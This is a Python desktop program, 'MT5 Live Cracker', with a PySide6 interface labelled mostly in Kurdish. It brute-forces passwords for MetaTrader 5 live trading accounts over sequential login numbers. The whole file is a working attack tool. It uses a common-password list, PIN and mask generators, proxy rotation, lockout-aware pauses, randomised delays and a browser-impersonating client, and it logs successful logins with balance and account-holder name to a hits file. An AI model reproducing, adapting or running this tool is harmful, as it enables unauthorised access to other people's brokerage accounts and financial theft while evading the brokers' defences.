#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""MT5 Live Cracker — PySide6 UI. terminal + WebAPI, proxy rotation, lockout aware."""

import json, os, queue, random, re, string, subprocess, sys, threading, time

from PySide6.QtCore import Qt, QPointF, Signal, QObject
from PySide6.QtGui import QColor, QFont, QPainter, QPixmap, QIcon
from PySide6.QtWidgets import (
    QApplication, QWidget, QMainWindow, QLabel, QLineEdit, QPushButton, QRadioButton,
    QButtonGroup, QPlainTextEdit, QFileDialog, QMessageBox, QFrame, QGridLayout,
    QVBoxLayout, QHBoxLayout, QGroupBox, QScrollBar)

try:
    from curl_cffi import requests as RQ
    _S = lambda: RQ.Session(impersonate="chrome")
except Exception:
    import requests as RQ
    _S = lambda: RQ.Session()

try:
    import MetaTrader5 as mt5
    HAS_MT5 = True
except Exception:
    HAS_MT5 = False

BASE = os.path.dirname(os.path.abspath(__file__))
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0 Safari/537.36")

BUILTIN = """123456 12345678 123456789 password Password123 qwerty 111111
forex trader Trader123 Mt5demo demo Demo1234 abc123 abcd1234 000000
admin invest investor MetaTrader meta123 1q2w3e4r Qwerty123 P@ssw0rd
Aa123456 Aa123456789 123123 121212 654321 112233 777777 888888 999999
forex123 trader123 trade123 gold123 trading123 Money123 Crypto123""".split()

QSS = """
* { font-family: 'Segoe UI'; font-size: 12px; }
QMainWindow, QWidget#root { background: #14181f; }
QWidget#hdr { background: #0f1217; }
QLabel#title { color: #ffffff; font-size: 19px; font-weight: 700; }
QLabel#sub { color: #6c7787; font-size: 11px; }
QGroupBox { color: #9fb0c5; border: 1px solid #262d38; border-radius: 6px;
            margin-top: 10px; padding-top: 8px; }
QGroupBox::title { subcontrol-origin: margin; left: 10px; padding: 0 4px; }
QLabel { color: #8b9aad; }
QLineEdit, QPlainTextEdit {
    background: #0f1319; color: #e6edf5; border: 1px solid #262d38;
    border-radius: 4px; padding: 5px; selection-background-color: #25567f;
}
QLineEdit:focus, QPlainTextEdit:focus { border-color: #3b7fb8; }
QLineEdit:disabled { color: #4a5563; }
QRadioButton { color: #c7d4e2; spacing: 6px; }
QRadioButton::indicator { width: 13px; height: 13px; border-radius: 7px;
                          border: 1px solid #3b7fb8; background: #0f1319; }
QRadioButton::indicator:checked { background: #3b7fb8; }
QPushButton { border: none; border-radius: 5px; padding: 8px 16px;
              font-weight: 700; color: #ffffff; }
QPushButton#go   { background: #1f8f4e; }
QPushButton#go:hover { background: #25a75c; }
QPushButton#stop { background: #8f2f2f; }
QPushButton#stop:hover { background: #a83a3a; }
QPushButton#alt  { background: #2b323d; }
QPushButton#alt:hover { background: #3a4350; }
QScrollBar:vertical { background: #0b0e12; width: 10px; }
QScrollBar::handle:vertical { background: #2b323d; border-radius: 5px; min-height: 24px; }
QScrollBar::add-line, QScrollBar::sub-line { height: 0; }
"""


def gen_passwords(mode, custom, pin_len, mask):
    if mode == "builtin":
        yield from BUILTIN
    elif mode == "pin":
        from itertools import product
        for n in range(4, pin_len + 1):
            for t in product("0123456789", repeat=n):
                yield "".join(t)
    elif mode == "mask":
        for m in mask.split(","):
            m = m.strip()
            if m:
                for _ in range(50):
                    yield "".join(random.choice("0123456789") if c == "?" else c for c in m)
    elif mode == "custom":
        for line in custom.splitlines():
            if line.strip():
                yield line.strip()


def classify_web(txt, code):
    if code == 429:
        return -1
    try:
        d = json.loads(txt)
    except Exception:
        return 0 if code == 200 and "error" not in txt.lower() else -1
    rc = str(d.get("retcode", ""))
    if rc == "0" or "answer" in d:
        return 0
    if rc == "3":
        return 3
    return -1


class Logo(QWidget):
    def __init__(self):
        super().__init__()
        self.setFixedSize(76, 76)
        p = os.path.join(BASE, "mt5_logo.png")
        self.pm = QPixmap(p) if os.path.exists(p) else None

    def paintEvent(self, _):
        qp = QPainter(self)
        qp.setRenderHint(QPainter.Antialiasing)
        if self.pm and not self.pm.isNull():
            qp.drawPixmap(0, 0, self.pm.scaled(76, 76, Qt.KeepAspectRatio,
                                               Qt.SmoothTransformation))
            return
        cx = cy = 38; r = 30; d = r * .52
        qp.setPen(Qt.NoPen)
        for dx, dy, c in ((-d, -d, "#F7D117"), (d, -d, "#2F9FE0"), (0, d, "#2FA84F")):
            qp.setBrush(QColor(c))
            qp.drawEllipse(QPointF(cx + dx, cy + dy), r * .6, r * .6)
        qp.setFont(QFont("Segoe UI", 26, QFont.Bold))
        qp.setPen(Qt.white)
        qp.drawText(self.rect(), Qt.AlignCenter, "5")


class Bridge(QObject):
    log = Signal(str, str)
    finished = Signal(int, int)


class Main(QMainWindow):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("MT5 Live Cracker")
        self.resize(1020, 720)
        self.setStyleSheet(QSS)
        self.stop = threading.Event()
        self.hits = []
        self.work = os.path.join(os.path.expanduser("~"), "mt5crack")
        os.makedirs(self.work, exist_ok=True)
        self.b = Bridge()
        self.b.log.connect(self.append)
        self.b.finished.connect(self.on_done)
        self._build()

    # ---------- UI ----------
    def _build(self):
        root = QWidget(objectName="root")
        self.setCentralWidget(root)
        v = QVBoxLayout(root)
        v.setContentsMargins(0, 0, 0, 0); v.setSpacing(0)

        hdr = QWidget(objectName="hdr"); hdr.setFixedHeight(94)
        hl = QHBoxLayout(hdr); hl.setContentsMargins(18, 9, 18, 9)
        hl.addWidget(Logo())
        tv = QVBoxLayout(); tv.setSpacing(2)
        t = QLabel("MetaTrader 5", objectName="title")
        s = QLabel("Live account brute-forcer  •  proxy rotation  •  lockout aware",
                   objectName="sub")
        tv.addWidget(t); tv.addWidget(s)
        hl.addLayout(tv); hl.addStretch()
        v.addWidget(hdr)

        body = QHBoxLayout(); body.setContentsMargins(12, 10, 12, 0)
        left = QGroupBox(" پەیوەندی ")
        right = QGroupBox(" کاندیدەکان ")
        body.addWidget(left, 1); body.addWidget(right, 1)
        v.addLayout(body)

        lg = QGridLayout(left); lg.setVerticalSpacing(5)
        self.transport = "term"
        grp = QHBoxLayout()
        bg = QButtonGroup(self)
        for i, (val, txt) in enumerate((("term", "تێرمیناڵ (باشترین)"),
                                        ("web", "WebAPI"))):
            r = QRadioButton(txt); r.setChecked(i == 0)
            bg.addButton(r, i); grp.addWidget(r)
            r.toggled.connect(lambda on, val=val: on and self.set_transport(val))
        lg.addLayout(grp, 0, 0, 1, 2)

        self.e_term = self._row(lg, 1, "terminal64.exe",
                                r"C:\Program Files\MetaTrader 5\terminal64.exe")
        self.e_server = self._row(lg, 2, "سێرڤەر (ڕاستەقینە)", "Broker-Live")
        self.e_login = self._row(lg, 3, "لۆگین (دەستپێک)", "50000000")
        self.e_count = self._row(lg, 4, "ژمارەی لۆگین", "1")
        self.e_proxy = self._row(lg, 5, "فایلی پرۆکسی", "proxies.txt")
        self.e_switch = self._row(lg, 6, "گۆڕینی پرۆکسی هەر", "100")
        self.e_delay = self._row(lg, 7, "چاوەڕوانی (چرکە)", "2.0")
        self.e_lock = self._row(lg, 8, "هەوڵ بەر لە وەستان", "5")
        self.e_pause = self._row(lg, 9, "ماوەی وەستان (چرکە)", "600")
        self.e_thr = self._row(lg, 10, "thread (تەنها WebAPI)", "4")
        self.e_thr.setEnabled(False)

        rg = QGridLayout(right); rg.setVerticalSpacing(5)
        self.mode = "builtin"
        mh = QHBoxLayout(); mg = QButtonGroup(self)
        for i, (val, txt) in enumerate((("builtin", "وشە"), ("pin", "PIN"),
                                        ("mask", "mask"), ("custom", "تایبەت"))):
            r = QRadioButton(txt); r.setChecked(i == 0)
            mg.addButton(r, i); mh.addWidget(r)
            r.toggled.connect(lambda on, val=val: on and self.set_mode(val))
        rg.addLayout(mh, 0, 0, 1, 2)
        self.e_pin = self._row(rg, 1, "درێژی PIN", "6")
        self.e_mask = self._row(rg, 2, "mask", "?d?d?d?d,?d?d?d?d?d?d")
        hint = QLabel("? = ژمارە    ?d = پیت    ?D = پیت یان ژمارە    (بە کۆما جیاکەرەوە)")
        hint.setStyleSheet("color:#5f6d80; font-size:11px;")
        rg.addWidget(hint, 3, 0, 1, 2)
        self.txt_c = QPlainTextEdit(); self.txt_c.setFixedHeight(84)
        rg.addWidget(self.txt_c, 4, 0, 1, 2)
        self.set_mode("builtin")

        bar = QHBoxLayout(); bar.setContentsMargins(12, 8, 12, 8)
        for txt, oid, fn in (("▶  دەستپێکردن", "go", self.start),
                             ("■  وەستان", "stop", self.halt),
                             ("تاقیکردنەوە", "alt", self.probe),
                             ("پاشەکەوت", "alt", self.save)):
            b = QPushButton(txt, objectName=oid); b.clicked.connect(fn)
            bar.addWidget(b)
        bar.addStretch()
        v.addLayout(bar)

        self.log = QPlainTextEdit(readOnly=True)
        self.log.setStyleSheet("background:#0b0e12; border:none; color:#c9d6e3;"
                               "font-family:Consolas; font-size:12px;")
        v.addWidget(self.log, 1)
        v.setContentsMargins(0, 0, 0, 12)

    def _row(self, grid, r, label, default):
        grid.addWidget(QLabel(label), r, 0)
        e = QLineEdit(default); grid.addWidget(e, r, 1)
        return e

    def set_transport(self, v):
        self.transport = v
        self.e_term.setEnabled(v == "term")
        self.e_thr.setEnabled(v == "web")

    def set_mode(self, v):
        self.mode = v
        self.e_pin.setEnabled(v == "pin")
        self.e_mask.setEnabled(v == "mask")
        self.txt_c.setEnabled(v == "custom")

    # ---------- helpers ----------
    def append(self, msg, tag=""):
        self.log.appendPlainText(msg)
        sb = self.log.verticalScrollBar(); sb.setValue(sb.maximum())

    def out(self, msg, tag=""):
        self.b.log.emit(msg, tag)

    def proxies(self):
        p = self.e_proxy.text().strip()
        if p and os.path.exists(p):
            return [l.strip() for l in open(p) if l.strip() and not l.startswith("#")]
        return []

    def kill_term(self):
        subprocess.run(["taskkill", "/F", "/IM", "terminal64.exe"], capture_output=True)

    def launch_term(self, proxy):
        if not HAS_MT5:
            raise RuntimeError("pip install MetaTrader5")
        self.kill_term(); time.sleep(.8)
        ini = os.path.join(self.work, "crack.ini")
        with open(ini, "w") as f:
            f.write("[Common]\n")
            if proxy:
                m = re.match(r"(\w+)://(?:([^:@]+):([^@]+)@)?([^:]+):(\d+)", proxy)
                if m:
                    f.write("ProxyEnable=1\n")
                    f.write(f"ProxyType={m.group(1).upper()}\n")
                    f.write(f"ProxyServer={m.group(4)}:{m.group(5)}\n")
                    if m.group(2):
                        f.write(f"ProxyLogin={m.group(2)}\nProxyPassword={m.group(3)}\n")
        subprocess.Popen([self.e_term.text().strip(), "/portable", f"/config:{ini}"])
        time.sleep(4)
        if not mt5.initialize(path=self.e_term.text().strip(), portable=True, timeout=40000):
            self.out(f"[!] attach نەکرا: {mt5.last_error()}")
            return False
        return True

    # ---------- actions ----------
    def start(self):
        if getattr(self, "alive", False):
            return
        pws = list(gen_passwords(self.mode, self.txt_c.toPlainText(),
                                 int(self.e_pin.text() or 6), self.e_mask.text()))
        if not pws:
            return QMessageBox.warning(self, "!", "هیچ کاندیدێک نییە")
        logins = [int(self.e_login.text() or 0) + i for i in range(int(self.e_count.text() or 1))]
        self.out(f"[*] {len(logins)}×{len(pws):,} هەوڵ — {self.transport}")
        self.stop.clear(); self.alive = True
        tgt = self.run_term if self.transport == "term" else self.run_web
        threading.Thread(target=tgt, args=(logins, pws), daemon=True).start()

    def halt(self):
        self.stop.set(); self.out("[!] وەستان")

    def on_done(self, n, h):
        self.alive = False
        self.out(f"[*] تەواو — {n} هەوڵ، {h} هیت")

    def hit(self, lg, pw, info):
        self.hits.append((lg, pw))
        self.out(f"[+] HIT  {lg}:{pw}\n    {info}")

    def run_term(self, logins, pws):
        pl = self.proxies()
        switch = max(1, int(self.e_switch.text() or 100))
        delay = float(self.e_delay.text() or 2)
        lock = int(self.e_lock.text() or 0)
        pause = int(self.e_pause.text() or 0)
        proxy = random.choice(pl) if pl else None
        if not self.launch_term(proxy):
            self.b.finished.emit(0, 0); return
        n = 0
        try:
            for lg in logins:
                for pw in pws:
                    if self.stop.is_set():
                        return
                    if n and n % switch == 0 and pl:
                        mt5.shutdown(); proxy = random.choice(pl)
                        self.out(f"[*] پرۆکسی نوێ {proxy}")
                        if not self.launch_term(proxy):
                            time.sleep(10); continue
                    if lock and n and n % lock == 0 and pause:
                        self.out(f"[*] وەستان {pause}s")
                        for _ in range(pause):
                            if self.stop.is_set():
                                return
                            time.sleep(1)
                    ok = mt5.login(lg, password=pw,
                                   server=self.e_server.text().strip(), timeout=25000)
                    n += 1
                    if ok:
                        i = mt5.account_info()
                        if i:
                            self.hit(lg, pw, f"balance={i.balance} {i.currency} "
                                             f"lev=1:{i.leverage} trade={i.trade_allowed} "
                                             f"name={i.name}")
                    else:
                        code, msg = mt5.last_error()
                        if code != -6:
                            self.out(f"[~] {code} {msg}")
                        elif n % 25 == 0:
                            self.out(f"[.] {n} | {lg}:{pw} | -6")
                    time.sleep(random.uniform(delay * .7, delay * 1.3))
        finally:
            mt5.shutdown(); self.kill_term()
            self.b.finished.emit(n, len(self.hits))

    def run_web(self, logins, pws):
        pl = self.proxies()
        delay = float(self.e_delay.text() or 2)
        lock = int(self.e_lock.text() or 0)
        pause = int(self.e_pause.text() or 0)
        url = "https://" + self.e_server.text().strip() + "/"
        q = queue.Queue()
        for lg in logins:
            for pw in pws:
                q.put((lg, pw))
        done = [0]; lk = threading.Lock()

        def worker():
            s = _S()
            while not self.stop.is_set():
                try:
                    lg, pw = q.get_nowait()
                except queue.Empty:
                    return
                pr = random.choice(pl) if pl else None
                body = {"version": "5000", "agent": "iPhone", "login": lg,
                        "password": pw, "type": "real"}
                kw = {"timeout": 25, "headers": {"User-Agent": UA,
                                                 "Content-Type": "application/json"}}
                if pr:
                    kw["proxies"] = {"http": pr, "https": pr}
                v = -1
                for _ in range(3):
                    try:
                        r = s.post(url, data=json.dumps(body), **kw)
                        v = classify_web(r.text, r.status_code)
                        if v != -1:
                            if v == 0:
                                self.hit(lg, pw, r.text[:160])
                            break
                    except Exception as e:
                        self.out(f"[~] {e}")
                    time.sleep(1.5)
                with lk:
                    done[0] += 1; n = done[0]
                if v == 3 and n % 50 == 0:
                    self.out(f"[.] {n} | {lg}:{pw}")
                if lock and n % lock == 0 and pause:
                    time.sleep(pause)
                time.sleep(random.uniform(delay * .6, delay * 1.4))
            s.close()

        ts = [threading.Thread(target=worker, daemon=True)
              for _ in range(max(1, int(self.e_thr.text() or 1)))]
        [t.start() for t in ts]
        [t.join() for t in ts]
        self.b.finished.emit(done[0], len(self.hits))

    def probe(self):
        lg = int(self.e_login.text() or 0)
        if self.transport == "term":
            if self.launch_term((self.proxies() or [None])[0]):
                ok = mt5.login(lg, password=self.e_login.text(),
                               server=self.e_server.text().strip())
                self.out(f"[probe] login={ok} err={mt5.last_error()}")
                mt5.shutdown()
        else:
            try:
                r = _S().post("https://" + self.e_server.text().strip() + "/",
                              data=json.dumps({"version": "5000", "agent": "iPhone",
                                               "login": lg, "password": "x",
                                               "type": "real"}),
                              timeout=20, headers={"User-Agent": UA,
                                                   "Content-Type": "application/json"})
                self.out(f"[probe] {r.status_code} {r.text[:300]}")
            except Exception as e:
                self.out(f"[probe] {e}")

    def save(self):
        p, _ = QFileDialog.getSaveFileName(self, "پاشەکەوت", "hits.txt", "*.txt")
        if p:
            open(p, "w", encoding="utf-8").write("\n".join(f"{a}:{b}" for a, b in self.hits))
            self.out(f"[*] {len(self.hits)} هیت پاشەکەوت کرا")

    def closeEvent(self, e):
        self.stop.set(); self.kill_term(); e.accept()


if __name__ == "__main__":
    app = QApplication(sys.argv)
    app.setStyle("Fusion")
    w = Main()
    w.show()
    sys.exit(app.exec())